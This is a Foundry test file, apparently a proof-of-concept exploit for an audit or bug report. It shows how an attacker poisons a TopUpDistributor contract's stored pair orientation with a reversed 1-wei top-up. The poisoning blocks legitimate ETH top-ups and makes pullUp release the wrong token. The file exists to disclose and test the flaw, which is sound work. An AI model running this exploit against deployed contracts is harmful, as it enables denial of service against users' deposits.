// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.24;

import { Test } from "forge-std/Test.sol";

import { Airlock } from "src/Airlock.sol";
import { InconsistentOrientation, SenderCannotPullUp, TopUpDistributor } from "src/TopUpDistributor.sol";

contract MockERC20 {
    string public name;
    string public symbol;
    uint8 public decimals = 18;

    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    constructor(string memory name_, string memory symbol_) {
        name = name_;
        symbol = symbol_;
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "BALANCE");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "BALANCE");
        require(allowance[from][msg.sender] >= amount, "ALLOWANCE");

        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;

        return true;
    }
}

contract TopUpOrientationPoisoningPoC is Test {
    Airlock internal airlock;
    TopUpDistributor internal distributor;

    MockERC20 internal assetToken;

    address internal airlockOwner = address(this);
    address internal attacker = makeAddr("attacker");
    address internal legitimateUser = makeAddr("legitimateUser");
    address internal approvedMigrator = makeAddr("approvedMigrator");
    address internal recipient = makeAddr("recipient");

    function setUp() public {
        airlock = new Airlock(airlockOwner);
        distributor = new TopUpDistributor(address(airlock));

        assetToken = new MockERC20("Doppler Asset", "DOP");

        vm.prank(airlockOwner);
        distributor.setPullUp(approvedMigrator, true);
    }

    function test_attackerCanPoisonETHTopUpOrientationWithOneWeiAsset() public {
        address asset = address(assetToken);
        address ethNumeraire = address(0);

        // Normal expected path:
        // distributor.topUp{value: amount}(asset, address(0), amount)
        //
        // But attacker uses reversed roles:
        // distributor.topUp(address(0), asset, 1)
        //
        // This stores isToken0 = true for pair (address(0), asset),
        // because address(0) < asset.

        assetToken.mint(attacker, 1);

        vm.startPrank(attacker);
        assetToken.approve(address(distributor), 1);
        distributor.topUp(address(0), asset, 1);
        vm.stopPrank();

        (uint256 poisonedAmount, bool poisonedIsToken0) = distributor.topUpOf(address(0), asset);

        emit log_string("========== AFTER ATTACKER POISON ==========");
        emit log_named_uint("storedAmount", poisonedAmount);
        emit log_named_string("storedIsToken0", poisonedIsToken0 ? "true" : "false");
        emit log_named_uint("distributorAssetBalance", assetToken.balanceOf(address(distributor)));

        assertEq(poisonedAmount, 1);
        assertTrue(poisonedIsToken0);
        assertEq(assetToken.balanceOf(address(distributor)), 1);

        // Legitimate user now tries the real intended top-up:
        // asset = Doppler token, numeraire = ETH.
        //
        // asset < address(0) is false.
        // Stored isToken0 is true.
        // So it reverts with InconsistentOrientation.

        vm.deal(legitimateUser, 10 ether);

        vm.prank(legitimateUser);
        vm.expectRevert(InconsistentOrientation.selector);
        distributor.topUp{ value: 10 ether }(asset, ethNumeraire, 10 ether);

        emit log_string("LEGITIMATE_ETH_TOPUP_REVERTED_WITH_INCONSISTENT_ORIENTATION");
    }

    function test_poisonedPullUpReleasesWrongSideTokenInsteadOfETH() public {
        address asset = address(assetToken);

        assetToken.mint(attacker, 1);

        vm.startPrank(attacker);
        assetToken.approve(address(distributor), 1);
        distributor.topUp(address(0), asset, 1);
        vm.stopPrank();

        uint256 recipientAssetBefore = assetToken.balanceOf(recipient);
        uint256 recipientEthBefore = recipient.balance;

        // Approved migrator pulls up the pair.
        // Because attacker stored isToken0 = true:
        // numeraire = token1 = asset token.
        //
        // So pullUp transfers asset token, not ETH.

        vm.prank(approvedMigrator);
        distributor.pullUp(address(0), asset, recipient);

        uint256 recipientAssetAfter = assetToken.balanceOf(recipient);
        uint256 recipientEthAfter = recipient.balance;

        emit log_string("========== AFTER PULLUP ==========");
        emit log_named_uint("recipientAssetBefore", recipientAssetBefore);
        emit log_named_uint("recipientAssetAfter", recipientAssetAfter);
        emit log_named_uint("recipientEthBefore", recipientEthBefore);
        emit log_named_uint("recipientEthAfter", recipientEthAfter);

        assertEq(recipientAssetAfter - recipientAssetBefore, 1);
        assertEq(recipientEthAfter, recipientEthBefore);

        (uint256 amountAfterPull,) = distributor.topUpOf(address(0), asset);
        assertEq(amountAfterPull, 0);
    }

    function test_nonApprovedCannotClearPoison() public {
        address asset = address(assetToken);

        assetToken.mint(attacker, 1);

        vm.startPrank(attacker);
        assetToken.approve(address(distributor), 1);
        distributor.topUp(address(0), asset, 1);
        vm.stopPrank();

        vm.prank(attacker);
        vm.expectRevert(SenderCannotPullUp.selector);
        distributor.pullUp(address(0), asset, attacker);

        (uint256 amountStillPoisoned, bool isToken0StillPoisoned) = distributor.topUpOf(address(0), asset);

        assertEq(amountStillPoisoned, 1);
        assertTrue(isToken0StillPoisoned);

        emit log_string("ATTACKER_CANNOT_CLEAR_POISON_WITHOUT_APPROVED_MIGRATOR");
    }
}
